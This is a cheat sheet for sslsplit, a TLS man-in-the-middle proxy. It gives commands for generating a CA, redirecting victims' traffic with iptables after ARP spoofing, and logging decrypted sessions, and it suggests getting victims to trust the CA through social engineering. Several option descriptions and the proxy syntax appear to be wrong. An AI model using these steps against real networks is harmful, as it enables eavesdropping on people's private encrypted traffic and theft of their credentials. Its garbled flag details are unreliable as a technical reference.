# Introduction
+ sslsplit is a transparent SSL/TLS interception proxy — a real MITM for encrypted traffic.
+ It terminates TLS on the front side and re-originates a fresh connection to the real server.
+ Requires a CA cert you control; victims must trust it (usually installed via a payload or social engineering).
+ Supports plain TCP, STARTTLS-style, NAT redirection, and unix sockets on the back end.

# Commands
1. **Generate a CA key + certificate (and a cert for sslsplit to leaf with):**
```bash
$ openssl genrsa -out key.pem 2048
$ openssl req -new -x509 -key key.pem -out cert.pem -days 1095 -subj "/CN=SplitCorp CA"
```

2. **Run sslsplit on port 8443, forwarding to the real 443 on loopback:**
```bash
$ sudo sslsplit -k key.pem -c cert.pem 0.0.0.0 8443 127.0.0.1 443
```
+ Line layout: `connect <listen-IP> <listen-port> <forward-IP> <forward-port>`.

3. **Redirect victim traffic into sslsplit with NAT (needs a MITM/routing position):**
```bash
$ sudo iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-ports 8443
```
+ Pair with `arpspoof` or `ettercap` to become the gateway first, then victims hit sslsplit transparently.

4. **Log every decrypted connection (PCAPs + plaintext) to a directory:**
```bash
$ sudo sslsplit -k key.pem -c cert.pem -l connect.log -S /tmp/sslsplit-logs 0.0.0.0 8443 127.0.0.1 443
```
+ `-S` splits logs per-connection; `-j` writes per-host PCAPs instead.

5. **Stealth + logging: one leaf cert, no compression, but still capture decryption:**
```bash
$ sudo sslsplit -k key.pem -c cert.pem -P -O -S /tmp/sslsplit-logs 0.0.0.0 8443 127.0.0.1 443
```
+ Combine `-P`, `-O`, and `-S` for one-cert/no-compression/per-connection logs in a single run.

## Options
+ `-k KEY / -c CERT` — CA private key and certificate to sign on-the-fly leaf certs.
+ `-j DIR` — write per-site PCAP files into a directory.
+ `-S DIR` — write per-connection content logs into a directory.
+ `-l LOG` — log connection attempts/metadata to a file.
+ `-P` — use the CA cert itself as leaf cert; `-O` — disable TLS compression.

## Notes
+ Install on Kali: `apt install sslsplit`.
+ Arch: `pacman -S sslsplit`, or `yay -S sslsplit(-git)` if your repos lack it.
+ Every victim device must trust `cert.pem` or browsers/apps will scream certificate warnings.
+ Certificate pinning will break sslsplit (mobile apps, some desktop clients) — expect those flows to fail.
+ The same port-forwarding pattern covers IMAPS/SMTPS/POP3S — just change the ports on each side.
+ Run with `-D` to daemonize once your redirect rules are proven working.
